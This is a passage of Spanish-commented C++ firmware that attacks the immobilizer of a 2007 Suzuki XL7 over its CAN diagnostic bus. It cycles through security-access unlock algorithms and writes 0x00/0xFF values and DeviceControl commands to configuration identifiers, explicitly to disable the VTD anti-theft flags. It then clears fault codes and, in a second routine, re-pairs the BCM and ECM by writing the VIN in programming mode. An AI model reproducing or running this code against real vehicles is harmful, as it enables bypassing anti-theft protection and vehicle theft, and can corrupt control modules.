                consecTimeouts++;
            }
        }

        if (immoSweepIdx_ >= 256) {
            Serial.printf("[IMMO] ✓ DID Sweep completo: %u DIDs soportados de 256\n", immoFoundCount_);
            for (uint8_t i = 0; i < immoFoundCount_; i++)
                Serial.printf("[IMMO]   → DID 0x%02X\n", immoFoundDIDs_[i]);

            // Fallback: use static list if sweep found nothing
            if (immoFoundCount_ == 0) {
                Serial.println("[IMMO] ⚠ Sweep vacío — usando lista estática");
                immoFoundCount_ = (IMMO_DID_COUNT < IMMO_MAX_DIDS) ? IMMO_DID_COUNT : IMMO_MAX_DIDS;
                memcpy(immoFoundDIDs_, IMMO_DIDS, immoFoundCount_);
            }
            immoDidIdx_ = 0;
            immoBeforeCount_ = 0;
            immoStep_ = IMMO_SNAPSHOT_BEFORE;
        }
        break;
    }

    // ── FASE 4: SNAPSHOT ANTES ─────────────────────────────────────────
    case IMMO_SNAPSHOT_BEFORE: {
        if (immoDidIdx_ < immoFoundCount_ && immoBeforeCount_ < IMMO_MAX_DIDS) {
            // TesterPresent cada 3 DIDs con HV re-wake
            if (immoDidIdx_ > 0 && (immoDidIdx_ % 3) == 0) {
                if (!gmlanTesterPresent(0x241, 0x641)) {
                    injectTDM641Template(); delay(50);
                    gmlanTesterPresent(0x241, 0x641);
                }
            }
            uint8_t did = immoFoundDIDs_[immoDidIdx_];
            snprintf(immoStatus_, sizeof(immoStatus_),
                     "ANTES: Leyendo DID 0x%02X (%u/%u)...", did, immoDidIdx_+1, immoFoundCount_);

            ImmoDIDSnapshot& s = immoBefore_[immoBeforeCount_];
            s.did = did;
            s.len = 0;
            s.nrc = 0;
            memset(s.data, 0, sizeof(s.data));

            uint8_t data[64]; uint8_t dLen = 0;
            ok = gmlanReadDID(did, data, dLen, 0x241, 0x641, 1500);
            if (ok && dLen > 0) {
                s.readable = true;
                s.len = (dLen > 32) ? 32 : dLen;
                memcpy(s.data, data, s.len);
                Serial.printf("[IMMO] ANTES DID 0x%02X (%s) = ", did, gmlanDidToString(did));
                for (uint8_t i = 0; i < s.len; i++) Serial.printf("%02X ", s.data[i]);
                Serial.printf("(%u bytes)\n", s.len);
            } else {
                s.readable = false;
                Serial.printf("[IMMO] ANTES DID 0x%02X — no responde\n", did);
            }
            immoBeforeCount_++;
            immoDidIdx_++;
        } else {
            Serial.printf("[IMMO] ✓ Snapshot ANTES completo: %u/%u DIDs leídos\n",
                immoBeforeCount_, immoFoundCount_);
            uint8_t readable = 0;
            for (uint8_t i = 0; i < immoBeforeCount_; i++) if (immoBefore_[i].readable) readable++;
            Serial.printf("[IMMO]   → %u respondieron, %u no respondieron\n",
                readable, immoBeforeCount_ - readable);
            immoRetry_ = 0;
            immoStep_ = IMMO_SECURITY_UNLOCK;
        }
        break;
    }

    // ── FASE 5: Security Access ────────────────────────────────────────
    case IMMO_SECURITY_UNLOCK: {
        strcpy(immoStatus_, "SecurityAccess — intentando desbloqueo...");
        Serial.println("[IMMO] ▶ Fase 5: SecurityAccess");

        // Intentar SPS primero
        ok = gmlanUnlockSPS(0x241, 0x641);
        if (ok) {
            Serial.println("[IMMO] ✓ Security SPS DESBLOQUEADO");
            immoSecurityOk_ = true;
        } else {
            Serial.println("[IMMO] SPS falló, intentando DevCtrl...");
            ok = gmlanUnlockDevCtrl(0x241, 0x641);
            if (ok) {
                Serial.println("[IMMO] ✓ Security DevCtrl DESBLOQUEADO");
                immoSecurityOk_ = true;
            } else {
                Serial.println("[IMMO] ⚠ Security sin multi-algoritmo, intentando full...");
                ok = gmlanUnlockSecurityFull(0x241, 0x641);
                if (ok) {
                    Serial.println("[IMMO] ✓ Security FULL DESBLOQUEADO");
                    immoSecurityOk_ = true;
                } else {
                    Serial.println("[IMMO] ⚠ Security FALLÓ — continuando sin unlock (lectura puede funcionar)");
                    immoSecurityOk_ = false;
                }
            }
        }

        snprintf(immoStatus_, sizeof(immoStatus_), "Security: %s",
                 immoSecurityOk_ ? "DESBLOQUEADO ✓" : "BLOQUEADO ✗");
        immoWriteIdx_ = 0;
        immoWriteLogCount_ = 0;
        immoStep_ = IMMO_WRITE_DISABLE;
        break;
    }

    // ── FASE 6: WriteDID — Intentos de anulación ───────────────────────
    case IMMO_WRITE_DISABLE: {
        // DIDs objetivo para escribir: Config DIDs que suelen contener flags VTD
        static const uint8_t WRITE_TARGETS[] = { 0xA1, 0xA2, 0xA3, 0xA4, 0xA5, 0xA0 };
        static const uint8_t WRITE_COUNT = sizeof(WRITE_TARGETS);
        // Valores a intentar: 0x00 (disable), 0xFF (all-ones)
        static const uint8_t WRITE_VALUES[][2] = {
            {0x00, 1}, // Intentar escribir 0x00 (1 byte)
            {0xFF, 1}, // Intentar escribir 0xFF (1 byte)
        };
        static const uint8_t VALUE_COUNT = 2;

        if (immoWriteIdx_ < WRITE_COUNT) {
            if (immoWriteIdx_ == 0) {
                gmlanTesterPresent(0x241, 0x641);  // keep-alive
            }
            uint8_t did = WRITE_TARGETS[immoWriteIdx_];

            // Intentar escribir 0x00 primero
            snprintf(immoStatus_, sizeof(immoStatus_),
                     "WriteDID 0x%02X = 0x00 (%u/%u)...", did, immoWriteIdx_+1, WRITE_COUNT);

            uint8_t wval = 0x00;
            ok = gmlanWriteDID(did, &wval, 1, 0x241, 0x641);

            if (immoWriteLogCount_ < 16) {
                ImmoWriteAttempt& wa = immoWriteLog_[immoWriteLogCount_++];
                wa.did = did;
                wa.value = 0x00;
                wa.success = ok;
                wa.nrc = ok ? 0 : 0xFF; // TODO: capture actual NRC
            }

            if (ok) {
                Serial.printf("[IMMO] ✅ WriteDID 0x%02X = 0x00 SUCCESS!\n", did);
            } else {
                Serial.printf("[IMMO] ✗ WriteDID 0x%02X = 0x00 failed\n", did);
                // Intentar con 0xFF
                wval = 0xFF;
                ok = gmlanWriteDID(did, &wval, 1, 0x241, 0x641);
                if (immoWriteLogCount_ < 16) {
                    ImmoWriteAttempt& wa = immoWriteLog_[immoWriteLogCount_++];
                    wa.did = did;
                    wa.value = 0xFF;
                    wa.success = ok;
                    wa.nrc = ok ? 0 : 0xFF;
                }
                if (ok) {
                    Serial.printf("[IMMO] ✅ WriteDID 0x%02X = 0xFF SUCCESS!\n", did);
                } else {
                    Serial.printf("[IMMO] ✗ WriteDID 0x%02X = 0xFF failed\n", did);
                }
            }
            immoWriteIdx_++;
        } else {
            Serial.println("[IMMO] WriteDID phase complete");
            immoWriteIdx_ = 0;
            immoStep_ = IMMO_DEVCTRL_DISABLE;
        }
        break;
    }

    // ── FASE 7: DeviceControl — Intentos de anulación ──────────────────
    case IMMO_DEVCTRL_DISABLE: {
        static const uint16_t CPIDS[] = {0x0100, 0x0101, 0x0102, 0x00FF, 0x0200, 0x0300};
        static const uint8_t CPID_COUNT = sizeof(CPIDS) / sizeof(CPIDS[0]);

        if (immoWriteIdx_ < CPID_COUNT) {
            if (immoWriteIdx_ == 0) gmlanTesterPresent(0x241, 0x641);
            uint16_t cpid = CPIDS[immoWriteIdx_];
            uint8_t ctrl[1] = {0x00};
            snprintf(immoStatus_, sizeof(immoStatus_),
                     "DevCtrl CPID=0x%04X (%u/%u)...", cpid, immoWriteIdx_+1, CPID_COUNT);
            ok = gmlanDeviceControl(cpid, ctrl, 1, 0x241, 0x641);
            Serial.printf("[IMMO] DevCtrl CPID=0x%04X: %s\n", cpid, ok ? "OK ✓" : "FAIL");
            immoWriteIdx_++;
        } else {
            Serial.println("[IMMO] DeviceControl phase complete");
            immoDidIdx_ = 0;
            immoAfterCount_ = 0;
            immoStep_ = IMMO_SNAPSHOT_AFTER;
        }
        break;
    }

    // ── FASE 8: SNAPSHOT DESPUÉS ───────────────────────────────────────
    case IMMO_SNAPSHOT_AFTER: {
        if (immoDidIdx_ < immoFoundCount_ && immoAfterCount_ < IMMO_MAX_DIDS) {
            // TesterPresent cada 3 DIDs con HV re-wake
            if (immoDidIdx_ > 0 && (immoDidIdx_ % 3) == 0) {
                if (!gmlanTesterPresent(0x241, 0x641)) {
                    injectTDM641Template(); delay(50);
                    gmlanTesterPresent(0x241, 0x641);
                }
            }
            uint8_t did = immoFoundDIDs_[immoDidIdx_];
            snprintf(immoStatus_, sizeof(immoStatus_),
                     "DESPUÉS: Leyendo DID 0x%02X (%u/%u)...", did, immoDidIdx_+1, immoFoundCount_);

            ImmoDIDSnapshot& s = immoAfter_[immoAfterCount_];
            s.did = did;
            s.len = 0;
            s.nrc = 0;
            memset(s.data, 0, sizeof(s.data));

            uint8_t data[64]; uint8_t dLen = 0;
            ok = gmlanReadDID(did, data, dLen, 0x241, 0x641, 1500);
            if (ok && dLen > 0) {
                s.readable = true;
                s.len = (dLen > 32) ? 32 : dLen;
                memcpy(s.data, data, s.len);
                Serial.printf("[IMMO] DESPUÉS DID 0x%02X = ", did);
                for (uint8_t i = 0; i < s.len; i++) Serial.printf("%02X ", s.data[i]);
                Serial.printf("(%u bytes)\n", s.len);
            } else {
                s.readable = false;
                Serial.printf("[IMMO] DESPUÉS DID 0x%02X — no responde\n", did);
            }
            immoAfterCount_++;
            immoDidIdx_++;
        } else {
            Serial.printf("[IMMO] ✓ Snapshot DESPUÉS completo: %u DIDs\n", immoAfterCount_);
            immoStep_ = IMMO_COMPARE_REPORT;
        }
        break;
    }

    // ── FASE 9: Comparar y Reportar ────────────────────────────────────
    case IMMO_COMPARE_REPORT: {
        strcpy(immoStatus_, "Comparando ANTES/DESPUÉS...");
        Serial.println("\n╔══════════════════════════════════════════════════════╗");
        Serial.println("║          IMMO ANALYZER — REPORTE DE CAMBIOS         ║");
        Serial.println("╠══════════════════════════════════════════════════════╣");

        uint8_t changesFound = 0;
        for (uint8_t i = 0; i < immoBeforeCount_ && i < immoAfterCount_; i++) {
            ImmoDIDSnapshot& b = immoBefore_[i];
            ImmoDIDSnapshot& a = immoAfter_[i];
            if (b.did != a.did) continue;

            if (b.readable != a.readable) {
                Serial.printf("║ DID 0x%02X: legibilidad cambió (%s → %s)\n",
                    b.did, b.readable?"OK":"FAIL", a.readable?"OK":"FAIL");
                changesFound++;
            } else if (b.readable && a.readable) {
                bool different = (b.len != a.len);
                if (!different) {
                    for (uint8_t j = 0; j < b.len; j++) {
                        if (b.data[j] != a.data[j]) { different = true; break; }
                    }
                }
                if (different) {
                    changesFound++;
                    Serial.printf("║ ★ DID 0x%02X (%s) CAMBIÓ:\n", b.did, gmlanDidToString(b.did));
                    Serial.printf("║   ANTES:   ");
                    for (uint8_t j = 0; j < b.len; j++) Serial.printf("%02X ", b.data[j]);
                    Serial.printf("\n║   DESPUÉS: ");
                    for (uint8_t j = 0; j < a.len; j++) Serial.printf("%02X ", a.data[j]);
                    Serial.println();
                    // Highlight specific changed bytes
                    Serial.printf("║   CAMBIOS: ");
                    uint8_t maxLen = (b.len > a.len) ? b.len : a.len;
                    for (uint8_t j = 0; j < maxLen; j++) {
                        uint8_t bv = (j < b.len) ? b.data[j] : 0;
                        uint8_t av = (j < a.len) ? a.data[j] : 0;
                        if (bv != av) Serial.printf("[%u]0x%02X→0x%02X ", j, bv, av);
                    }
                    Serial.println();
                }
            }
        }
        if (changesFound == 0) {
            Serial.println("║  Sin cambios detectados en ningún DID.");
            Serial.println("║  → Security puede haber bloqueado las escrituras.");
        }
        Serial.printf("║  Total cambios: %u\n", changesFound);
        Serial.println("╚══════════════════════════════════════════════════════╝\n");

        // Write attempts summary
        Serial.println("[IMMO] === WRITE ATTEMPTS LOG ===");
        for (uint8_t i = 0; i < immoWriteLogCount_; i++) {
            auto& w = immoWriteLog_[i];
            Serial.printf("[IMMO]   WriteDID 0x%02X = 0x%02X → %s\n",
                w.did, w.value, w.success ? "✅ OK" : "❌ FAIL");
        }

        snprintf(immoStatus_, sizeof(immoStatus_),
                 "Análisis completo: %u cambios detectados", changesFound);
        immoStep_ = IMMO_CLEAR_DTCS;
        break;
    }

    // ── FASE 10: Clear DTCs ────────────────────────────────────────────
    case IMMO_CLEAR_DTCS: {
        strcpy(immoStatus_, "Limpiando DTCs...");
        Serial.println("[IMMO] ▶ Fase 10: ClearDTCs");
        gmlanTesterPresent(0x241, 0x641);
        gmlanClearAllDTCs(0x241, 0x641);
        Serial.println("[IMMO] ClearDTCs enviado");
        immoStep_ = IMMO_RETURN_NORMAL;
        break;
    }

    // ── FASE 11: Return to Normal ──────────────────────────────────────
    case IMMO_RETURN_NORMAL: {
        strcpy(immoStatus_, "ReturnToNormal...");
        Serial.println("[IMMO] ▶ Fase 11: ReturnToNormal");
        gmlanReturnToNormal(0x241, 0x641);
        immoStep_ = IMMO_COMPLETE;
        strcpy(immoStatus_, "IMMO Analyzer COMPLETO");
        advancedOpState_ = OP_IDLE;
        Serial.println("[IMMO] ★ Análisis COMPLETO — Revisa el reporte de cambios");
        break;
    }

    case IMMO_FAILED: {
        gmlanReturnToNormal(0x241, 0x641);
        advancedOpState_ = OP_IDLE;
        Serial.println("[IMMO] ✗ IMMO Analyzer FAILED");
        break;
    }

    default: break;
    } // switch
}

String SuzukiReverseEngineering::buildImmoAnalyzerJSON() const {
    StaticJsonDocument<4096> doc;
    doc["type"] = "immo_analyzer_status";
    doc["running"] = (immoStep_ > IMMO_IDLE && immoStep_ < IMMO_COMPLETE);

    static const char* stepNames[] = {
        "IDLE","PROBE_BCM","INIT_DIAG","DISABLE_COMM","DID_SWEEP",
        "SNAPSHOT_ANTES","SECURITY_UNLOCK","WRITE_DISABLE","DEVCTRL_DISABLE",
        "SNAPSHOT_DESPUES","COMPARAR","CLEAR_DTCS","RETURN_NORMAL",
        "COMPLETE","FAILED"
    };
    uint8_t si = (immoStep_ < 15) ? immoStep_ : 14;
    doc["step"]      = stepNames[si];
    doc["stepNum"]   = immoStep_;
    doc["status"]    = immoStatus_;
    doc["securityOk"]= immoSecurityOk_;

    // Snapshot ANTES
    JsonArray before = doc.createNestedArray("before");
    for (uint8_t i = 0; i < immoBeforeCount_; i++) {
        const ImmoDIDSnapshot& s = immoBefore_[i];
        JsonObject d = before.createNestedObject();
        char dh[8]; sprintf(dh, "0x%02X", s.did);
        d["did"] = dh;
        d["name"] = gmlanDidToString(s.did);
        d["ok"] = s.readable;
        if (s.readable && s.len > 0) {
            char hex[96] = "";
            for (uint8_t j = 0; j < s.len && j < 32; j++) {
                char t[4]; sprintf(t, "%02X ", s.data[j]); strcat(hex, t);
            }
            d["hex"] = hex;
            d["len"] = s.len;
            // ASCII representation (printable only)
            char ascii[33] = "";
            for (uint8_t j = 0; j < s.len && j < 32; j++) {
                ascii[j] = (s.data[j] >= 0x20 && s.data[j] < 0x7F) ? (char)s.data[j] : '.';
            }
            ascii[s.len < 32 ? s.len : 32] = '\0';
            d["ascii"] = ascii;
        }
    }

    // Snapshot DESPUÉS
    JsonArray after = doc.createNestedArray("after");
    for (uint8_t i = 0; i < immoAfterCount_; i++) {
        const ImmoDIDSnapshot& s = immoAfter_[i];
        JsonObject d = after.createNestedObject();
        char dh[8]; sprintf(dh, "0x%02X", s.did);
        d["did"] = dh;
        d["name"] = gmlanDidToString(s.did);
        d["ok"] = s.readable;
        if (s.readable && s.len > 0) {
            char hex[96] = "";
            for (uint8_t j = 0; j < s.len && j < 32; j++) {
                char t[4]; sprintf(t, "%02X ", s.data[j]); strcat(hex, t);
            }
            d["hex"] = hex;
            d["len"] = s.len;
        }
    }

    // Cambios detectados
    JsonArray changes = doc.createNestedArray("changes");
    for (uint8_t i = 0; i < immoBeforeCount_ && i < immoAfterCount_; i++) {
        const ImmoDIDSnapshot& b = immoBefore_[i];
        const ImmoDIDSnapshot& a = immoAfter_[i];
        if (b.did != a.did) continue;
        bool changed = (b.readable != a.readable);
        if (!changed && b.readable && a.readable) {
            if (b.len != a.len) changed = true;
            else {
                for (uint8_t j = 0; j < b.len; j++) {
                    if (b.data[j] != a.data[j]) { changed = true; break; }
                }
            }
        }
        if (changed) {
            JsonObject c = changes.createNestedObject();
            char dh[8]; sprintf(dh, "0x%02X", b.did);
            c["did"] = dh;
            c["name"] = gmlanDidToString(b.did);
            // Before hex
            char bh[96] = ""; 
            if (b.readable) { for (uint8_t j = 0; j < b.len; j++) { char t[4]; sprintf(t, "%02X ", b.data[j]); strcat(bh, t); } }
            else strcpy(bh, "N/A");
            c["before"] = bh;
            // After hex
            char ah[96] = "";
            if (a.readable) { for (uint8_t j = 0; j < a.len; j++) { char t[4]; sprintf(t, "%02X ", a.data[j]); strcat(ah, t); } }
            else strcpy(ah, "N/A");
            c["after"] = ah;
        }
    }

    // Write log
    JsonArray wlog = doc.createNestedArray("writeLog");
    for (uint8_t i = 0; i < immoWriteLogCount_; i++) {
        const ImmoWriteAttempt& w = immoWriteLog_[i];
        JsonObject wl = wlog.createNestedObject();
        char dh[8]; sprintf(dh, "0x%02X", w.did);
        wl["did"]   = dh;
        char vh[6]; sprintf(vh, "0x%02X", w.value);
        wl["value"] = vh;
        wl["ok"]    = w.success;
    }

    String out;
    serializeJson(doc, out);
    return out;
}

// ═══════════════════════════════════════════════════════════════════════
//  VTD REINSERT / REINITIALIZE — Re-pair BCM↔ECM
// ═══════════════════════════════════════════════════════════════════════
//  Procedimiento completo de re-emparejamiento del inmovilizador:
//    FASE 1 — BCM (SWCAN GMLAN):
//      1. Probe BCM
//      2. Leer VIN del BCM (DID 0x90 o broadcasts)
//      3. InitDiagOp → Security → ProgrammingMode
//      4. Timer 10 minutos con TesterPresent
//      5. ReturnToNormal
//    FASE 2 — ECM (CANHS UDS):
//      6. Extended Session en ECM (0x7E0/0x7E8)
//      7. Programming Session en ECM
//      8. Security Unlock ECM
//      9. Escribir VIN en ECM (WriteDID 0x2E → DID 0xF190)
//     10. Clear DTCs en ambos
//
//  Esto sincroniza el VIN entre BCM y ECM, condición necesaria
//  para que el PK3+ permita arrancar el motor.
// ═══════════════════════════════════════════════════════════════════════

bool SuzukiReverseEngineering::startVTDReinsert() {
    if (advancedOpState_ != OP_IDLE && advancedOpState_ != OP_COMPLETE && advancedOpState_ != OP_ERROR) {
        lastError_ = "Otra operación activa";
        return false;
    }
    advancedOpState_ = OP_VTD_REINSERT;
    vtdReinsertStep_ = VTDR_PROBE_BCM;
    vtdReinsertLastMs_ = 0;
    vtdReinsertTimerStart_ = 0;
    vtdReinsertLastTP_ = 0;
    vtdReinsertRetry_ = 0;
    vtdReinsertVinOk_ = false;
    memset(vtdReinsertVin_, 0, sizeof(vtdReinsertVin_));
    memset(vtdReinsertStatus_, 0, sizeof(vtdReinsertStatus_));
    strcpy(vtdReinsertStatus_, "Iniciando...");
    vtdBcmTx_ = 0x241;
    vtdBcmRx_ = 0x641;
    vtdAddrIdx_ = 0;
    vtdAlgoIdx_ = 0;

    Serial.println("╔═══════════════════════════════════════════════════════════╗");
    Serial.println("║  VTD REINSERT — Re-pair BCM↔ECM (Full Reinitialize)      ║");
    Serial.println("║  Suzuki XL7 2007 — PK3+ VTD System                       ║");
    Serial.println("║  Fase 1: BCM Learn (SWCAN) + Fase 2: ECM VIN (CANHS)     ║");
    Serial.println("╚═══════════════════════════════════════════════════════════╝");
    return true;
}

void SuzukiReverseEngineering::stopVTDReinsert() {
    if (advancedOpState_ == OP_VTD_REINSERT) {
        // Try to return BCM to normal
        uint8_t reqRtn[1] = { GMLAN_SID_RETURN_TO_NORMAL };
        uint8_t resp[16]; uint16_t rLen = sizeof(resp);
        gmlanSendRaw(vtdBcmTx_, vtdBcmRx_, reqRtn, 1, resp, rLen);
        advancedOpState_ = OP_IDLE;
        vtdReinsertStep_ = VTDR_IDLE;
        Serial.println("[VTD-RI] ⏹ VTD Reinsert STOPPED");
    }
}

bool SuzukiReverseEngineering::isVTDReinsertRunning() const {
    return vtdReinsertStep_ > VTDR_IDLE && vtdReinsertStep_ < VTDR_COMPLETE;
}

String SuzukiReverseEngineering::buildVTDReinsertJSON() const {
    StaticJsonDocument<512> doc;
    doc["type"] = "vtd_reinsert_status";
    doc["running"] = isVTDReinsertRunning();
    static const char* stepNames[] = {
        "IDLE","PROBE_BCM","READ_VIN","CAPTURE_BC","INIT_BCM","SEC_BCM",
        "PROG_BCM","TIMER_BCM","RETURN_BCM","PROBE_ECM","INIT_ECM",
        "SEC_ECM","WRITE_VIN","CLEAR_DTCS","COMPLETE","FAILED"
    };
    uint8_t si = (vtdReinsertStep_ < 16) ? vtdReinsertStep_ : 15;
    doc["step"] = stepNames[si];
    doc["stepNum"] = vtdReinsertStep_;
    doc["status"] = vtdReinsertStatus_;
    doc["vin"] = vtdReinsertVin_;
    doc["vinOk"] = vtdReinsertVinOk_;
    // Timer info
    if (vtdReinsertStep_ == VTDR_TIMER_BCM && vtdReinsertTimerStart_ > 0) {
        uint32_t elapsed = (millis() - vtdReinsertTimerStart_) / 1000;
        uint32_t remaining = (elapsed < VTD_TIMER_SECONDS) ? (VTD_TIMER_SECONDS - elapsed) : 0;
        doc["elapsed"] = elapsed;
        doc["remaining"] = remaining;
    }
    char buf[512];
    serializeJson(doc, buf);
    return String(buf);
}

void SuzukiReverseEngineering::updateVTDReinsert() {
    uint32_t now = millis();
    // Rate-limit steps (except timer)
    if (vtdReinsertStep_ != VTDR_TIMER_BCM && (now - vtdReinsertLastMs_ < 400)) return;
    vtdReinsertLastMs_ = now;

    uint8_t resp[64];
    uint16_t rLen;

    switch (vtdReinsertStep_) {

    // ─── FASE 1: BCM (SWCAN GMLAN) ──────────────────────────────────

    case VTDR_PROBE_BCM: {
        if (vtdAddrIdx_ >= VTD_BCM_ADDR_COUNT) {
            snprintf(vtdReinsertStatus_, sizeof(vtdReinsertStatus_), "FAILED: BCM no responde");
            Serial.println("[VTD-RI] ✗ BCM no responde en ninguna dirección");
            vtdReinsertStep_ = VTDR_FAILED;
            advancedOpState_ = OP_ERROR;
            break;
        }
        vtdBcmTx_ = VTD_BCM_ADDRS[vtdAddrIdx_].tx;
        vtdBcmRx_ = VTD_BCM_ADDRS[vtdAddrIdx_].rx;
        snprintf(vtdReinsertStatus_, sizeof(vtdReinsertStatus_), "Probing %s...", VTD_BCM_ADDRS[vtdAddrIdx_].name);

        uint8_t tpReq[1] = { GMLAN_SID_TESTER_PRESENT };
        rLen = sizeof(resp);
        configureUDS(swUds_, vtdBcmTx_, vtdBcmRx_, 1500);

        Serial.printf("[VTD-RI] Probe %s (0x%03X→0x%03X) ... ", VTD_BCM_ADDRS[vtdAddrIdx_].name, vtdBcmTx_, vtdBcmRx_);

        if (gmlanSendRaw(vtdBcmTx_, vtdBcmRx_, tpReq, 1, resp, rLen) &&
            rLen >= 1 && resp[0] == (GMLAN_SID_TESTER_PRESENT + 0x40)) {
            Serial.println("✓ BCM FOUND!");
            vtdReinsertStep_ = VTDR_READ_BCM_VIN;
        } else {
            Serial.println("✗");
            vtdAddrIdx_++;
        }
        break;
    }

    case VTDR_READ_BCM_VIN: {
        snprintf(vtdReinsertStatus_, sizeof(vtdReinsertStatus_), "Leyendo VIN del BCM (DID 0x90)...");
        Serial.printf("[VTD-RI] ReadDID 0x90 (VIN) → 0x%03X ... ", vtdBcmTx_);

        // Intentar leer VIN via GMLAN ReadDID (0x1A, DID 0x90)
        uint8_t didReq[2] = { 0x1A, 0x90 };
        rLen = sizeof(resp);
        if (gmlanSendRaw(vtdBcmTx_, vtdBcmRx_, didReq, 2, resp, rLen) &&
            rLen >= 3 && resp[0] == 0x5A && resp[1] == 0x90) {
            // VIN en bytes 2..18 (17 chars)
            uint8_t vinLen = (rLen - 2 > 17) ? 17 : (rLen - 2);
            memcpy(vtdReinsertVin_, &resp[2], vinLen);
            vtdReinsertVin_[vinLen] = '\0';
            vtdReinsertVinOk_ = true;
            Serial.printf("✓ VIN=%s\n", vtdReinsertVin_);
            vtdReinsertStep_ = VTDR_INIT_DIAG_BCM;
        } else {
            Serial.printf("✗ NRC=0x%02X — intentando broadcasts...\n", (rLen >= 3) ? resp[2] : 0xFF);
            vtdReinsertStep_ = VTDR_CAPTURE_BROADCAST;
        }
        break;
    }

    case VTDR_CAPTURE_BROADCAST: {
        snprintf(vtdReinsertStatus_, sizeof(vtdReinsertStatus_), "Capturando VIN de broadcasts...");

        // Verificar si ya tenemos VIN/serial de broadcasts pasivos
        if (broadcastVinLen_ > 0) {
            strncpy(vtdReinsertVin_, broadcastVin_, 17);
            vtdReinsertVin_[17] = '\0';
            vtdReinsertVinOk_ = true;
            Serial.printf("[VTD-RI] ✓ VIN de broadcasts: %s\n", vtdReinsertVin_);
            vtdReinsertStep_ = VTDR_INIT_DIAG_BCM;
        } else if (broadcastSerialLen_ > 0) {
            // Usar serial como fallback (no es VIN pero identifica el BCM)
            Serial.printf("[VTD-RI] ⚠ VIN no disponible, usando BCM Serial: %s\n", broadcastSerial_);
            // Intentar construir VIN parcial o continuar sin VIN
            vtdReinsertVinOk_ = false;
            vtdReinsertStep_ = VTDR_INIT_DIAG_BCM;
        } else {
            // Esperar un poco para capturar broadcasts
            vtdReinsertRetry_++;
            if (vtdReinsertRetry_ < 10) {
                // Drenar frames del bus para alimentar feedBroadcastFrame
                Serial.printf("[VTD-RI] Esperando broadcasts... (%u/10)\n", vtdReinsertRetry_);
            } else {
                Serial.println("[VTD-RI] ⚠ No se pudo obtener VIN — continuando sin él");
                vtdReinsertVinOk_ = false;
                vtdReinsertRetry_ = 0;
                vtdReinsertStep_ = VTDR_INIT_DIAG_BCM;
            }
        }
        break;
    }

    case VTDR_INIT_DIAG_BCM: {
        snprintf(vtdReinsertStatus_, sizeof(vtdReinsertStatus_), "BCM: InitDiagOp (sesión diagnóstica)");
        uint8_t sub = 0x02; // DisableAllDTCs
        rLen = sizeof(resp);
        Serial.printf("[VTD-RI] InitDiagOp (0x10 0x02) → BCM ... ");

        if (vtdGMLANSend(GMLAN_SID_INITIATE_DIAG_OP, &sub, 1, resp, rLen) &&
            rLen >= 1 && resp[0] == (GMLAN_SID_INITIATE_DIAG_OP + 0x40)) {
            Serial.println("✓ OK");
        } else {
            Serial.printf("✗ NRC=0x%02X — continuando\n", (rLen >= 3) ? resp[2] : 0xFF);
        }
        vtdReinsertStep_ = VTDR_SECURITY_BCM;
        vtdAlgoIdx_ = 0;
        vtdReinsertRetry_ = 0;
        break;
    }

    case VTDR_SECURITY_BCM: {
        snprintf(vtdReinsertStatus_, sizeof(vtdReinsertStatus_), "BCM: SecurityAccess (algo %u/%u)", vtdAlgoIdx_, VTD_KEY_ALGO_COUNT);

        // Request seed
        uint8_t sub = GMLAN_SA_SPS_REQUEST_SEED;
        rLen = sizeof(resp);
        bool unlocked = false;

        if (vtdGMLANSend(GMLAN_SID_SECURITY_ACCESS, &sub, 1, resp, rLen) &&
            rLen >= 2 && resp[0] == (GMLAN_SID_SECURITY_ACCESS + 0x40)) {
            if (rLen >= 4) {
                uint16_t seed = ((uint16_t)resp[2] << 8) | resp[3];
                if (seed == 0) {
                    Serial.println("[VTD-RI] BCM ya desbloqueado (seed=0)");
                    unlocked = true;
                } else {
                    // Try current algorithm
                    if (vtdTrySecurityAlgorithm(seed, vtdAlgoIdx_)) {
                        Serial.printf("[VTD-RI] ★ BCM Security UNLOCKED (algo %u) ★\n", vtdAlgoIdx_);
                        unlocked = true;
                    } else {
                        vtdAlgoIdx_++;
                        if (vtdAlgoIdx_ >= VTD_KEY_ALGO_COUNT) {
                            Serial.println("[VTD-RI] ✗ Todas las claves fallaron — continuando");
                            unlocked = false; // Continue anyway
                            vtdReinsertStep_ = VTDR_PROG_MODE_BCM;
                        } else {
                            delay(200); feedWatchdog();
                            break; // Retry with next algo
                        }
                    }
                }
            }
        } else {
            uint8_t nrc = (rLen >= 3) ? resp[2] : 0xFF;
            if (nrc == 0x37) { // requiredTimeDelayNotExpired
                vtdReinsertRetry_++;
                if (vtdReinsertRetry_ < 3) { delay(10000); feedWatchdog(); break; }
            }
            Serial.printf("[VTD-RI] Security NRC=0x%02X — continuando\n", nrc);
        }
        if (unlocked || vtdAlgoIdx_ >= VTD_KEY_ALGO_COUNT) {
            vtdReinsertStep_ = VTDR_PROG_MODE_BCM;
        }
        break;
    }

    case VTDR_PROG_MODE_BCM: {
        snprintf(vtdReinsertStatus_, sizeof(vtdReinsertStatus_), "BCM: ProgrammingMode");

        // RequestProgramming (0xA5 0x01)
        uint8_t sub1 = 0x01;
        rLen = sizeof(resp);
        Serial.printf("[VTD-RI] ProgrammingMode (0xA5 0x01) ... ");
        if (vtdGMLANSend(GMLAN_SID_PROGRAMMING_MODE, &sub1, 1, resp, rLen) &&
            rLen >= 1 && resp[0] == (GMLAN_SID_PROGRAMMING_MODE + 0x40)) {
            Serial.println("✓ RequestProgramming OK");
        } else {
            Serial.printf("✗ NRC=0x%02X\n", (rLen >= 3) ? resp[2] : 0xFF);
        }
        delay(200);
        feedWatchdog();

        // EnableProgramming (0xA5 0x03)
        uint8_t sub3 = 0x03;
        rLen = sizeof(resp);
        Serial.printf("[VTD-RI] ProgrammingMode (0xA5 0x03) ... ");
        if (vtdGMLANSend(GMLAN_SID_PROGRAMMING_MODE, &sub3, 1, resp, rLen) &&
            rLen >= 1 && resp[0] == (GMLAN_SID_PROGRAMMING_MODE + 0x40)) {
            Serial.println("✓ EnableProgramming OK");
        } else {
            Serial.printf("✗ NRC=0x%02X\n", (rLen >= 3) ? resp[2] : 0xFF);
        }

        // Iniciar timer de 10 minutos
        vtdReinsertTimerStart_ = millis();
        vtdReinsertLastTP_ = millis();
        vtdReinsertStep_ = VTDR_TIMER_BCM;
        Serial.println("╔════════════════════════════════════════════════╗");
        Serial.println("║  VTD REINSERT — TIMER 10 MIN (BCM Learn)      ║");
        Serial.println("║  Mantener IGN ON, no desconectar               ║");
        Serial.println("╚════════════════════════════════════════════════╝");
        break;
    }

    case VTDR_TIMER_BCM: {
        uint32_t elapsed = (now - vtdReinsertTimerStart_) / 1000;
